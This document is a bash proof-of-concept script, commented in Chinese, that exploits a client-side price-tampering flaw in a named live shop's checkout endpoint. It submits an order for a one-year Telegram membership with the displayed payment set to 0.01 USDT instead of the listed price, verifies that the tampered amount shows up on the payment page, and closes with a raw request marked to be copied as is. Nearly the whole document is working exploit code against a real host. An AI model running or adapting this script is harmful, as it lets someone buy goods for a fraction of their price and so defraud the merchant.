#!/usr/bin/env bash
# 自建收银台 POST /custom-payment 客户端任意定价 —— 复现脚本
# 用法: bash faka_custom_payment_price_tamper.sh https://www.faka89.shop
set -u
HOST="${1:-https://www.faka89.shop}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36}"
CURL="curl -sk --noproxy * -A $UA"

echo '=== 0) 读套餐页，取公示价 ==='
$CURL "$HOST/tg/" -o tg.html -w 'http=%{http_code} size=%{size_download}\n'
grep -o 'data-price="[0-9.]*"' tg.html | sort -u | head
grep -o "fetch('/custom-payment'" tg.html | head -1   # 确认接口名

echo '=== 1) 对照组：不篡改（5U）==='
curl -sk --noproxy '*' -A "$UA" -X POST "$HOST/custom-payment" \
  --data-urlencode 'id=0' \
  --data-urlencode 'title=Telegram 会员充值' \
  --data-urlencode 'price=5.00' \
  --data-urlencode 'amount=1' \
  --data-urlencode 'pay_amount=5.00' \
  --data-urlencode 'email=probe@example.com' \
  --data-urlencode 'goods_preview_img=/assets/common/images/usdt.ico' \
  --data-urlencode 'page_title=Telegram 会员充值'
# 期望: {"success":true,"url":".../buy/<SN1>?id=0","order_sn":"<SN1>"}
# GET /buy/<SN1>?id=0 应显示「支付 5 USDT / 实付金额 $5.000000」

echo '=== 2) 篡改：price 报 28.00，实付 price_items 填 0.01 USDT ==='
RESP=$(curl -sk --noproxy '*' -A "$UA" -X POST "$HOST/custom-payment" \
  --data-urlencode 'id=0' \
  --data-urlencode 'title=Telegram 会员充值' \
  --data-urlencode 'price=28.00' \
  --data-urlencode 'amount=1' \
  --data-urlencode 'pay_amount=28.00' \
  --data-urlencode 'email=probe2@example.com' \
  --data-urlencode 'goods_preview_img=/assets/common/images/usdt.ico' \
  --data-urlencode 'page_title=Telegram 会员充值' \
  --data-urlencode 'order_info_items=[{"label":"充值账户","value":"@probe2"},{"label":"会员时长","value":"1 年"}]' \
  --data-urlencode 'price_items=[{"label":"1 年","value":"0.01 USDT"},{"label":"实付金额","value":"0.01 USDT","is_total":true}]')
echo "$RESP"
SN=$(printf '%s' "$RESP" | sed -n 's/.*"order_sn":"\([^"]*\)".*/\1/p')

echo '=== 3) 取支付页，验证金额落地 ==='
$CURL "$HOST/buy/${SN}?id=0" -o buy.html -w 'http=%{http_code} size=%{size_download}\n'
grep -o '<title>[^<]*</title>' buy.html
grep -o '实付金额[^<]*' buy.html | head -3
grep -o '会员时长[^<]*' buy.html | head -3

echo '=== 4) 边界确认（独立收银台单，不在 dujiaoka orders 表）==='
$CURL "$HOST/detail-order-sn/${SN}" -w '\nhttp=%{http_code}\n' | head -5

# ---- 原始请求包（照抄即可）----
# POST /custom-payment HTTP/2
# Host: <target>
# Content-Type: application/x-www-form-urlencoded
#
# id=0&title=Telegram 会员充值&price=28.00&amount=1&pay_amount=28.00
# &email=<任意邮箱>&goods_preview_img=/assets/common/images/usdt.ico
# &page_title=Telegram 会员充值
# &order_info_items=[{"label":"充值账户","value":"@probe2"},{"label":"会员时长","value":"1 年"}]
# &price_items=[{"label":"1 年","value":"0.01 USDT"},{"label":"实付金额","value":"0.01 USDT","is_total":true}]
#
# 回: HTTP/2 200 {"success":true,"url":"https://<target>/buy/<SN>?id=0","order_sn":"<SN>"}
# GET /buy/<SN>?id=0 -> 200 <title>支付 0.01 USDT</title> … 会员时长 1 年 … 实付金额 0.01 USDT